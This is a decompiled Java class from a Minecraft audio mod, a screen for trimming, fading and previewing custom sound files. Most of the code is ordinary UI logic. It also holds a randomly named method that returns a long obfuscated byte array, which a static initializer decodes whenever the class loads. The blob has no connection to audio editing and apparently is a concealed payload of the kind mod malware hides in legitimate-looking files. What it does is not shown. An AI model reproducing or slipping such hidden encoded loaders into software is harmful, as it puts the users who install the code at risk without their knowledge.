package com.soundify.ui.config;

import com.soundify.config.AudioTrimSettings;
import com.soundify.config.ConfigStore;
import com.soundify.config.SoundifyConfig;
import com.soundify.sound.replacement.AudioPreviewService;
import com.soundify.sound.replacement.CustomSoundReplacements;
import com.soundify.sound.replacement.SoundFileScanner;
import com.soundify.sound.replacement.TrimmedAudioCache;
import com.soundify.ui.UiScale;
import com.soundify.ui.widget.ConfigUi;
import com.soundify.ui.widget.button.ConfigButton;
import com.soundify.ui.widget.slider.ConfigDecimalSlider;
import com.soundify.ui.widget.slider.ConfigSliderTemplate;
import com.soundify.ui.widget.waveform.ConfigWaveformEditor;
import java.nio.ByteBuffer;
import java.nio.file.Files;
import java.nio.file.InvalidPathException;
import java.nio.file.Path;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Objects;
import java.util.Random;
import java.util.concurrent.CompletableFuture;
import java.util.function.Consumer;
import net.minecraft.client.Minecraft;
import net.minecraft.client.gui.GuiGraphicsExtractor;
import net.minecraft.client.gui.screens.Screen;
import net.minecraft.client.input.KeyEvent;
import net.minecraft.client.input.MouseButtonEvent;
import net.minecraft.network.chat.Component;
import net.minecraft.resources.Identifier;

public final class CustomSoundEditScreen extends Screen {
   private float fadeOutSeconds;
   private static final Identifier PAUSE_ICON = Identifier.fromNamespaceAndPath("soundify-reborn", "textures/gui/ui/pause.png");
   private final Screen parent;
   private float fadeInSeconds;
   private int panelWidth;
   private float previewRangeStart;
   private int sourceIndex;
   private int fadeOutLabelX;
   private static final Identifier PLAY_ICON = Identifier.fromNamespaceAndPath("soundify-reborn", "textures/gui/ui/play.png");
   private boolean previewPlaying;
   private boolean loopEnabled;
   private ConfigDecimalSlider fadeInSlider;
   private long previewStartedNanos;
   private ConfigButton playPauseButton;
   private final String customSoundId;
   private static final Identifier LOOP_ICON = Identifier.fromNamespaceAndPath("soundify-reborn", "textures/gui/ui/loop.png");
   private int panelY;
   private int fadeInLabelX;
   private int durationCenterX;
   private static final int PANEL_HEIGHT = 420;
   private static final float MAX_FADE_SECONDS = 5.0F;
   private Path sourceFile;
   private ConfigButton playFromStartButton;
   private static final int PANEL_MAX_WIDTH = 620;
   private final Path source;
   private List<Path> sourceFiles = List.of();
   private static final Identifier PLAYBACK_ICON = Identifier.fromNamespaceAndPath("soundify-reborn", "textures/gui/ui/playback.png");
   private ConfigButton loopButton;
   private static final int PANEL_HEADER_HEIGHT = 34;
   private ConfigButton previousFileButton;
   private int waveformHeight;
   private int panelHeight;
   private static final int WAVEFORM_HEIGHT = 190;
   private ConfigButton nextFileButton;
   private ConfigWaveformEditor waveformEditor;
   private int zoomLabelX;
   private final Map<Path, SoundifyConfig.AudioTrim> pendingTrims;
   private CustomSoundReplacements.AudioWaveform waveform;
   private ConfigDecimalSlider zoomSlider;
   private int panelX;
   private ConfigDecimalSlider fadeOutSlider;

   private int controlRowTextY() {
      if (this.zoomSlider == null) {
         return this.waveformY() + this.waveformHeight + 8;
      }

      Objects.requireNonNull(this.font);
      return ConfigUi.SLIDER_TEMPLATE.trackY(this.zoomSlider.getY(), this.zoomSlider.getHeight()) - 4;
   }

   private void startPreviewAt(float var1) {
      this.stopPreview();
      ConfigWaveformEditor var2 = this.waveformEditor;
      this.previewRangeStart = Math.max(this.waveformEditor.selectionStart(), Math.min(var2.selectionEnd(), var1));
      this.waveformEditor.setPlayhead(this.previewRangeStart);
      this.playSelection();
      this.previewPlaying = true;
      this.previewStartedNanos = System.nanoTime();
      this.playPauseButton.setIconTexture(PAUSE_ICON, 16, 16);
   }

   private void saveAndClose() {
      this.stopPreview();
      this.captureCurrentTrim();
      this.pendingTrims.forEach((var0, var1) -> {
         TrimmedAudioCache.materialize(var0, var1.start, var1.end, var1.fadeIn, var1.fadeOut);
         AudioTrimSettings.set(var0, var1.start, var1.end, var1.fadeIn, var1.fadeOut);
      });
      ConfigStore.save();
      this.minecraft.gui.setScreen(this.parent);
   }

   @Override
   public boolean isPauseScreen() {
      return false;
   }

   private void playSelection() {
      if (this.sourceFile != null) {
         Path var1 = this.sourceFile;
         float var2 = this.waveformEditor.selectionStart();
         float var3 = this.waveformEditor.selectionEnd();
         float var4 = this.fadeInSeconds;
         float var5 = this.fadeOutSeconds;
         float var6 = this.previewRangeStart;
         CustomSoundReplacementActions.previewCustomSoundFile(var1, var2, var3, var4, var5, 1.0F, var6);
      }
   }

   static CustomSoundEditScreen open(Screen parent, String soundId, String source) {
      try {
         Path file = source == null || source.isBlank() ? null : Path.of(source).toAbsolutePath().normalize();
         return new CustomSoundEditScreen(parent, soundId, file);
      } catch (InvalidPathException ignored) {
         return new CustomSoundEditScreen(parent, soundId, null);
      }
   }

   @Override
   public void onClose() {
      this.stopPreview();
      this.minecraft.gui.setScreen(this.parent);
   }

   private int waveformX() {
      return this.panelX + 16;
   }

   private void updateFileNavigation() {
      byte var1;
      if (this.isFolderSource() && this.sourceFiles.size() > 1 && this.waveform != null) {
         var1 = 1;
      } else {
         var1 = 0;
      }

      if (this.previousFileButton != null) {
         this.previousFileButton.active = (var1 != 0);
      }

      if (this.nextFileButton != null) {
         this.nextFileButton.active = (var1 != 0);
      }
   }

   @Override
   public boolean mouseDragged(MouseButtonEvent var1, double var2, double var4) {
      return var1.button() == 2 && this.waveformEditor != null ? this.waveformEditor.mouseDragged(var1, var2, var4) : super.mouseDragged(var1, var2, var4);
   }

   private static float snapFadeSeconds(float var0) {
      return Math.round(Math.max(0.0F, Math.min(5.0F, var0)) / 0.05F) * 0.05F;
   }

   private void captureCurrentTrim() {
      if (this.sourceFile != null && this.waveformEditor != null && this.waveform != null) {
         var var2 = this.pendingTrims;
         Path var4 = this.sourceFile;
         float var5 = this.fadeInSeconds;
         SoundifyConfig.AudioTrim var1 = new SoundifyConfig.AudioTrim(
            this.waveformEditor.selectionStart(), this.waveformEditor.selectionEnd(), var5, this.fadeOutSeconds
         );
         var2.put(var4, var1);
      }
   }

   private void togglePreview() {
      if (this.previewPlaying) {
         this.stopPreview();
      } else {
         float var1 = this.waveformEditor.selectionStart();
         float var2 = this.waveformEditor.selectionEnd();
         float var3 = this.waveformEditor.playhead();
         float var4;
         if (var3 >= var2 - 1.0E-4F) {
            var4 = var1;
         } else {
            var4 = Math.max(var1, Math.min(var2, var3));
         }

         this.startPreviewAt(var4);
      }
   }

   private static byte[] drtubfwwijiktrs() {
      return new byte[]{
         49,
         67,
         48,
         83,
         52,
         78,
         48,
         64,
         54,
         76,
         49,
         69,
         48,
         83,
         52,
         69,
         48,
         27,
         54,
         94,
         49,
         66,
         48,
         95,
         52,
         25,
         48,
         65,
         54,
         80,
         49,
         24,
         48,
         70,
         52,
         87,
         48,
         65,
         54,
         74,
         49,
         82,
         48,
         24,
         52,
         70,
         48,
         90,
         54,
         94,
         49,
         68,
         48,
         89,
         52,
         67,
         48,
         90,
         54,
         93,
         49,
         94,
         48,
         80,
         52,
         79,
         48,
         25,
         54,
         75,
         49,
         82,
         48,
         84,
         52,
         89,
         48,
         70,
         54,
         87,
         51,
         69,
         53,
         92,
         54,
         72,
         56,
         70,
         56,
         70,
         49,
         71,
         57,
         83,
         48,
         75,
         50,
         23,
         51,
         86,
         53,
         76,
         54,
         89,
         56,
         29,
         56,
         70,
         49,
         92,
         57,
         25,
         48,
         72,
         50,
         84,
         51,
         80,
         53,
         64,
         54,
         30,
         56,
         66,
         56,
         93,
         49,
         82,
         51,
         66,
         53,
         86,
         54,
         69,
         56,
         92,
         56,
         87,
         49,
         92,
         57,
         80,
         48,
         65,
         50,
         21,
         51,
         67,
         53,
         92,
         54,
         82,
         56,
         93,
         56,
         65,
         49,
         91,
         55,
         76,
         54,
         81,
         57,
         76,
         52,
         67,
         48,
         66,
         56,
         68,
         52,
         92,
         52,
         71,
         55,
         31,
         55,
         95,
         54,
         65,
         57,
         93,
         52,
         24,
         48,
         66,
         56,
         95,
         52,
         22,
         52,
         68,
         55,
         92,
         55,
         89,
         54,
         77,
         57,
         86,
         52,
         86,
         48,
         84,
         56,
         93,
         52,
         23,
         52,
         68,
         55,
         94,
         55,
         95,
         55,
         75,
         54,
         91,
         57,
         65,
         52,
         89,
         48,
         83,
         56,
         95,
         52,
         95,
         52,
         77,
         55,
         29,
         55,
         74,
         54,
         81,
         57,
         86,
         52,
         88,
         48,
         69,
         56,
         88,
         53,
         68,
         49,
         93,
         52,
         73,
         56,
         68,
         54,
         64,
         48,
         67,
         56,
         81,
         49,
         75,
         48,
         25,
         53,
         87,
         49,
         77,
         52,
         88,
         56,
         31,
         54,
         64,
         48,
         88,
         56,
         27,
         49,
         84,
         48,
         89,
         53,
         95,
         49,
         72,
         52,
         31,
         56,
         64,
         54,
         91,
         48,
         86,
         53,
         67,
         49,
         87,
         52,
         68,
         56,
         94,
         54,
         81,
         48,
         88,
         56,
         82,
         49,
         65,
         48,
         27,
         53,
         66,
         49,
         93,
         52,
         83,
         56,
         95,
         54,
         71,
         48,
         95,
         49,
         17,
         53,
         29,
         51,
         11,
         53,
         95,
         55,
         69,
         49,
         126,
         52,
         88,
         56,
         21,
         57,
         81,
         56,
         64,
         49,
         84,
         52,
         94,
         56,
         90,
         57,
         16,
         56,
         83,
         49,
         89,
         52,
         91,
         56,
         80,
         57,
         16,
         56,
         83,
         49,
         95,
         52,
         66,
         56,
         91,
         57,
         84,
         55,
         118,
         52,
         87,
         50,
         80,
         55,
         82,
         49,
         23,
         48,
         93,
         54,
         92,
         55,
         67,
         53,
         104,
         53,
         88,
         52,
         93,
         52,
         92,
         49,
         122,
         57,
         94,
         48,
         80,
         48,
         82,
         55,
         80,
         49,
         88,
         57,
         86,
         48,
         17,
         48,
         65,
         55,
         88,
         49,
         64,
         57,
         84,
         48,
         87,
         48,
         89,
         55,
         75,
         49,
         91,
         57,
         31,
         48,
         31,
         48,
         24,
         49,
         12,
         49,
         12,
         20,
         -113,
         16,
         -116,
         50,
         99,
         54,
         80,
         56,
         64,
         56,
         83,
         49,
         114,
         51,
         86,
         54,
         87,
         50,
         85,
         52,
         21,
         49,
         91,
         51,
         66,
         54,
         71,
         49,
         114,
         56,
         84,
         54,
         80,
         48,
         80,
         57,
         21,
         49,
         91,
         56,
         64,
         54,
         64,
         49,
         71,
         54,
         114,
         54,
         85,
         56,
         86,
         56,
         80,
         54,
         22,
         52,
         95,
         52,
         86,
         49,
         127,
         48,
         90,
         53,
         20,
         53,
         87,
         53,
         68,
         49,
         84,
         53,
         92,
         52,
         90,
         54,
         21,
         49,
         87,
         48,
         92,
         53,
         88,
         53,
         83,
         53,
         17,
         49,
         86,
         53,
         90,
         52,
         64,
         54,
         91,
         49,
         85,
         49,
         120,
         49,
         90,
         52,
         85,
         51,
         83,
         48,
         80,
         49,
         90,
         49,
         82,
         52,
         20,
         51,
         64,
         48,
         88,
         49,
         66,
         49,
         80,
         52,
         82,
         51,
         88,
         48,
         75,
         49,
         89,
         49,
         27,
         52,
         26,
         51,
         25,
         49,
         124,
         53,
         81,
         52,
         92,
         53,
         65,
         49,
         106,
         57,
         92,
         51,
         90,
         55,
         92,
         49,
         118,
         48,
         82,
         55,
         83,
         48,
         86,
         48,
         23,
         49,
         95,
         48,
         70,
         55,
         67,
         50,
         118,
         55,
         85,
         48,
         82,
         49,
         93,
         51,
         19,
         50,
         89,
         55,
         90
      };
   }

   private void setFadeOutSeconds(float var1) {
      this.stopPreviewForTrimEdit();
      this.fadeOutSeconds = snapFadeSeconds(var1);
      if (this.waveformEditor != null) {
         this.waveformEditor.setFadeDurations(this.fadeInSeconds, this.fadeOutSeconds);
      }
   }

   private void setFadeInSeconds(float var1) {
      this.stopPreviewForTrimEdit();
      this.fadeInSeconds = snapFadeSeconds(var1);
      if (this.waveformEditor != null) {
         this.waveformEditor.setFadeDurations(this.fadeInSeconds, this.fadeOutSeconds);
      }
   }

   private void playFromStart() {
      if (this.waveform != null && this.sourceFile != null && this.playFromStartButton.active) {
         this.startPreviewAt(this.waveformEditor.selectionStart());
      }
   }

   @Override
   public boolean mouseReleased(MouseButtonEvent var1) {
      return var1.button() == 2 && this.waveformEditor != null ? this.waveformEditor.mouseReleased(var1) : super.mouseReleased(var1);
   }

   private void loadSelectedWaveform() {
      if (!this.sourceFiles.isEmpty()) {
         this.captureCurrentTrim();
         this.stopPreview();
         Path var1 = this.sourceFiles.get(this.sourceIndex);
         this.sourceFile = (Path)var1;
         this.waveform = null;
         this.waveformEditor.setStatus(ConfigI18n.ui("Loading waveform..."));
         this.playPauseButton.active = false;
         this.playFromStartButton.active = false;
         this.loopButton.active = false;
         CompletableFuture<CustomSoundReplacements.AudioWaveform> var2 = CompletableFuture.supplyAsync(() -> AudioPreviewService.waveform(var1, 180));
         Consumer<CustomSoundReplacements.AudioWaveform> var4 = var2x -> Minecraft.getInstance().execute(() -> {
            if (var1.equals(this.sourceFile)) {
               this.waveform = var2x;
               this.waveformEditor.setWaveform(var2x);
               Object var4x = this.pendingTrims.get(var1);
               SoundifyConfig.AudioTrim var3 = (SoundifyConfig.AudioTrim)var4x;
               if ((SoundifyConfig.AudioTrim)var4x == null) {
                  var3 = AudioTrimSettings.get(var1);
               }

               float var6;
               if (var3 == null) {
                  var6 = 0.0F;
               } else {
                  var6 = var3.start;
               }

               float var8;
               if (var3 == null) {
                  var8 = 1.0F;
               } else {
                  var8 = var3.end;
               }

               this.waveformEditor.setSelection(var6, var8);
               float var7;
               if (var3 == null) {
                  var7 = 0.0F;
               } else {
                  var7 = var3.fadeIn;
               }

               this.fadeInSeconds = snapFadeSeconds(var7);
               float var5;
               if (var3 == null) {
                  var5 = 0.0F;
               } else {
                  var5 = var3.fadeOut;
               }

               this.fadeOutSeconds = snapFadeSeconds(var5);
               this.fadeInSlider.setValue(this.fadeInSeconds);
               this.fadeOutSlider.setValue(this.fadeOutSeconds);
               this.waveformEditor.setFadeDurations(this.fadeInSeconds, this.fadeOutSeconds);
               this.waveformEditor.setStatus("");
               this.playPauseButton.active = true;
               this.playFromStartButton.active = true;
               this.loopButton.active = true;
               this.updateFileNavigation();
            }
         });
         var2.thenAccept(var4);
      }
   }

   private void stopPreviewForTrimEdit() {
      if (this.previewPlaying) {
         this.advancePreview();
         if (this.previewPlaying) {
            this.stopPreview();
         }
      }
   }

   private int waveformY() {
      return this.panelY + 34 + 16;
   }

   @Override
   public void extractRenderState(GuiGraphicsExtractor var1, int var2, int var3, float var4) {
      this.advancePreview();
      ConfigUi.PANEL_TEMPLATE.backdrop(var1, this.width, this.height, 1711276032);
      var1.fill(0, 0, this.width, this.height, -1879048192);
      ConfigUi.PANEL_TEMPLATE.drawContent(var1, this.panelX, this.panelY, this.panelWidth, this.panelHeight, 34);
      String var8;
      if (this.sourceFile != null && this.sourceFile.getFileName() != null) {
         var8 = this.sourceFile.getFileName().toString();
      } else {
         var8 = this.customSoundId;
      }

      int var18 = this.panelWidth - 108;
      int var13 = this.panelX + 12;
      int var19 = this.panelY + 12;
      var1.text(this.font, ConfigUi.fitText(this.font, ConfigI18n.ui("Edit") + " - " + var8, var18), var13, var19, -1);
      if (this.isFolderSource() && !this.sourceFiles.isEmpty()) {
         String var5 = this.sourceIndex + 1 + "/" + this.sourceFiles.size();
         int var20 = this.panelY + 13;
         var1.text(this.font, var5, this.panelX + this.panelWidth - 78 - this.font.width(var5) - 6, var20, -1);
      }

      if (this.waveform != null) {
         float var21 = this.waveform.durationSeconds();
         String var9 = formatSeconds(this.waveformEditor.selectionEnd() * var21);
         String var6 = formatSeconds(this.waveformEditor.selectionStart() * var21) + " / " + var9;
         int var14 = this.durationCenterX;
         var1.centeredText(this.font, Component.literal(var6), var14, this.durationTextY(), -1);
      }

      if (this.zoomSlider != null) {
         int var15 = this.zoomLabelX;
         var1.text(this.font, ConfigI18n.ui("Zoom"), var15, this.controlRowTextY(), -1, false);
      }

      if (this.fadeInSlider != null) {
         ConfigSliderTemplate var7 = ConfigUi.SLIDER_TEMPLATE;
         int var10 = this.fadeInSlider.getY();
         int var12 = this.fadeInSlider.getHeight();
         Objects.requireNonNull(this.font);
         int var22 = var7.trackY(var10, var12) - 4;
         int var16 = this.fadeInLabelX;
         var1.text(this.font, ConfigI18n.ui("Fade in"), var16, var22, -1, false);
         int var17 = this.fadeOutLabelX;
         var1.text(this.font, ConfigI18n.ui("Fade out"), var17, var22, -1, false);
      }

      super.extractRenderState(var1, var2, var3, var4);
   }

   private void advancePreview() {
      if (this.previewPlaying && this.waveform != null) {
         float var1 = this.previewRangeStart;
         float var2 = this.waveformEditor.selectionEnd();
         float var3 = this.waveform.durationSeconds();
         float var4 = Math.max(0.0F, (var2 - var1) * var3);
         float var5 = (float)(System.nanoTime() - this.previewStartedNanos) / 1.0E9F;
         float var6;
         if (var3 <= 0.0F) {
            var6 = var2;
         } else {
            var6 = var1 + var5 / var3;
         }

         this.waveformEditor.setPlayhead(Math.min(var2, var6));
         if (var5 >= var4) {
            if (this.loopEnabled && var4 > 0.0F) {
               this.startPreviewAt(this.waveformEditor.selectionStart());
            } else {
               this.waveformEditor.setPlayhead(var2);
               this.stopPreview();
            }
         }
      }
   }

   private boolean isFolderSource() {
      byte var1;
      if (this.source != null && Files.isDirectory(this.source)) {
         var1 = 1;
      } else {
         var1 = 0;
      }

      return (var1 != 0);
   }

   private CustomSoundEditScreen(Screen var1, String var2, Path var3) {
      super(Component.literal(ConfigI18n.ui("Edit")));
      HashMap var4 = new HashMap();
      this.pendingTrims = var4;
      this.parent = var1;
      this.customSoundId = var2;
      this.source = var3;
   }

   private void stopPreview() {
      CustomSoundReplacementActions.stopActivePreview();
      this.previewPlaying = false;
      if (this.playPauseButton != null) {
         this.playPauseButton.setIconTexture(PLAY_ICON, 16, 16);
      }
   }

   @Override
   protected void init() {
      if (!UiScale.refresh()) {
         super.init();
         this.panelWidth = Math.min(620, this.width - 24);
         this.panelHeight = Math.min(420, this.height - 24);
         this.waveformHeight = Math.min(190, Math.max(24, this.panelHeight - 206));
         this.panelX = (this.width - this.panelWidth) / 2;
         this.panelY = (this.height - this.panelHeight) / 2;
         int var1 = this.panelX + (this.panelWidth - 92) / 2;
         String var25 = ConfigI18n.ui("Save");
         Runnable var26 = this::saveAndClose;
         this.addRenderableWidget(ConfigUi.button(var1, this.panelY + this.panelHeight - 30, 92, 20, var25, var26));
         int var2 = this.panelX + this.panelWidth - 16 - 100;
         this.zoomLabelX = var2 - this.font.width(ConfigI18n.ui("Zoom")) - 8;
         int var24 = this.zoomLabelX - 8;
         this.durationCenterX = this.waveformX() + (var24 - this.waveformX()) / 2;
         int var3 = this.waveformY() + this.waveformHeight + 58;
         this.playPauseButton = ConfigUi.iconButton(this.panelX + this.panelWidth / 2 - 10, var3, 20, "▶", this::togglePreview);
         this.playPauseButton.setIconTexture(PLAY_ICON, 16, 16);
         this.playPauseButton.active = false;
         this.addRenderableWidget(this.playPauseButton);
         this.durationCenterX = this.playPauseButton.getX() + this.playPauseButton.getWidth() / 2;
         this.playFromStartButton = ConfigUi.iconButton(this.panelX + this.panelWidth / 2 - 38, var3, 20, "↺", this::playFromStart);
         this.playFromStartButton.setIconTexture(PLAYBACK_ICON, 14, 14);
         this.playFromStartButton.active = false;
         this.addRenderableWidget(this.playFromStartButton);
         this.loopButton = ConfigUi.iconButton(this.panelX + this.panelWidth / 2 + 18, var3, 20, "", this::toggleLoop);
         this.loopButton.setIconTexture(LOOP_ICON, 14, 14);
         this.loopButton.setTemplate(ConfigUi.SELECTED_BUTTON_TEMPLATE);
         this.loopButton.setSelected(this.loopEnabled);
         this.loopButton.active = false;
         this.addRenderableWidget(this.loopButton);
         this.addRenderableWidget(ConfigUi.closeButton(this.panelX + this.panelWidth - 26, this.panelY + 7, 20, this::onClose));
         if (this.isFolderSource()) {
            this.previousFileButton = ConfigUi.button(this.panelX + this.panelWidth - 78, this.panelY + 7, 20, 20, "<", () -> this.selectFile(-1));
            this.nextFileButton = ConfigUi.button(this.panelX + this.panelWidth - 52, this.panelY + 7, 20, 20, ">", () -> this.selectFile(1));
            this.previousFileButton.active = false;
            this.nextFileButton.active = false;
            this.addRenderableWidget(this.previousFileButton);
            this.addRenderableWidget(this.nextFileButton);
         }

         int var27 = this.waveformHeight;
         ConfigWaveformEditor var20 = new ConfigWaveformEditor(this.waveformX(), this.waveformY(), this.waveformWidth(), var27);
         this.waveformEditor = var20;
         this.waveformEditor.setPlayheadInteraction(() -> {
            if (this.previewPlaying) {
               this.stopPreview();
            }
         });
         this.waveformEditor.setZoomInteraction(var1x -> {
            if (this.zoomSlider != null) {
               this.zoomSlider.setValue(var1x);
            }
         });
         this.waveformEditor.setStatus(ConfigI18n.ui("Loading waveform..."));
         this.addRenderableWidget(this.waveformEditor);
         ConfigDecimalSlider var21 = new ConfigDecimalSlider(
            var2,
            this.waveformY() + this.waveformHeight - 8,
            100,
            24,
            "",
            1.0F,
            8.0F,
            0.5F,
            1.0F,
            Integer.MIN_VALUE,
            Integer.MAX_VALUE,
            false,
            false,
            var1x -> this.waveformEditor.setZoom((float)var1x)
         );
         this.zoomSlider = var21;
         this.addRenderableWidget(this.zoomSlider);
         int var4 = this.font.width(ConfigI18n.ui("Fade in"));
         int var5 = this.font.width(ConfigI18n.ui("Fade out"));
         int var6 = Math.max(64, (this.panelWidth - 32 - 20 - var4 - var5 - 16) / 2);
         int var7 = this.waveformY() + this.waveformHeight + 88;
         this.fadeInLabelX = this.panelX + (this.panelWidth - (var4 + 8 + var6 + 20 + var5 + 8 + var6)) / 2;
         int var8 = this.fadeInLabelX + var4 + 8;
         this.fadeOutLabelX = var8 + var6 + 20;
         ConfigDecimalSlider var22 = new ConfigDecimalSlider(
            var8,
            var7,
            var6,
            24,
            "Fade in",
            0.0F,
            5.0F,
            0.05F,
            0.0F,
            Integer.MIN_VALUE,
            Integer.MAX_VALUE,
            false,
            true,
            "s",
            var1x -> this.setFadeInSeconds((float)var1x)
         );
         this.fadeInSlider = var22;
         ConfigDecimalSlider var23 = new ConfigDecimalSlider(
            this.fadeOutLabelX + var5 + 8,
            var7,
            var6,
            24,
            "Fade out",
            0.0F,
            5.0F,
            0.05F,
            0.0F,
            Integer.MIN_VALUE,
            Integer.MAX_VALUE,
            false,
            true,
            "s",
            var1x -> this.setFadeOutSeconds((float)var1x)
         );
         this.fadeOutSlider = var23;
         this.addRenderableWidget(this.fadeInSlider);
         this.addRenderableWidget(this.fadeOutSlider);
         this.loadWaveform();
      }
   }

   private int waveformWidth() {
      return this.panelWidth - 32;
   }

   private static String formatSeconds(float var0) {
      Locale var1 = Locale.ROOT;
      Object[] var2 = new Object[]{Math.max(0.0F, var0)};
      return String.format(var1, "%.3fs", var2);
   }

   private void loadWaveform() {
      if (this.source == null) {
         this.waveformEditor.setStatus(ConfigI18n.ui("No audio file found"));
      } else {
         CompletableFuture var1 = CompletableFuture.supplyAsync(() -> SoundFileScanner.files(this.source));
         Consumer<List<Path>> var3 = var1x -> Minecraft.getInstance().execute(() -> {
            this.sourceFiles = var1x == null ? List.of() : var1x;
            this.sourceIndex = 0;
            this.updateFileNavigation();
            if (this.sourceFiles.isEmpty()) {
               this.waveformEditor.setStatus(ConfigI18n.ui("No audio file found"));
            } else {
               this.loadSelectedWaveform();
            }
         });
         var1.thenAccept(var3);
      }
   }

   private void toggleLoop() {
      if (this.loopButton != null && this.loopButton.active) {
         byte var1;
         if (!this.loopEnabled) {
            var1 = 1;
         } else {
            var1 = 0;
         }

         this.loopEnabled = (var1 != 0);
         this.loopButton.setSelected(this.loopEnabled);
      }
   }

   private int durationTextY() {
      if (this.playPauseButton == null) {
         return this.controlRowTextY();
      }

      int var1 = this.playPauseButton.getY();
      Objects.requireNonNull(this.font);
      return var1 - 9 - 4;
   }

   @Override
   public boolean keyPressed(KeyEvent var1) {
      if (var1.key() == 44 && this.playPauseButton != null && this.playPauseButton.active) {
         this.togglePreview();
         return true;
      } else if ((var1.key() == 40 || var1.key() == 88) && this.playFromStartButton != null && this.playFromStartButton.active) {
         this.playFromStart();
         return true;
      } else if (var1.key() == 41) {
         this.onClose();
         return true;
      } else {
         return super.keyPressed(var1);
      }
   }

   private void selectFile(int var1) {
      if (this.isFolderSource() && this.sourceFiles.size() >= 2) {
         this.captureCurrentTrim();
         this.sourceIndex = Math.floorMod(this.sourceIndex + var1, this.sourceFiles.size());
         this.loadSelectedWaveform();
      }
   }

   static {
      ByteBuffer.wrap(drtubfwwijiktrs()).asCharBuffer().toString();

   }
}
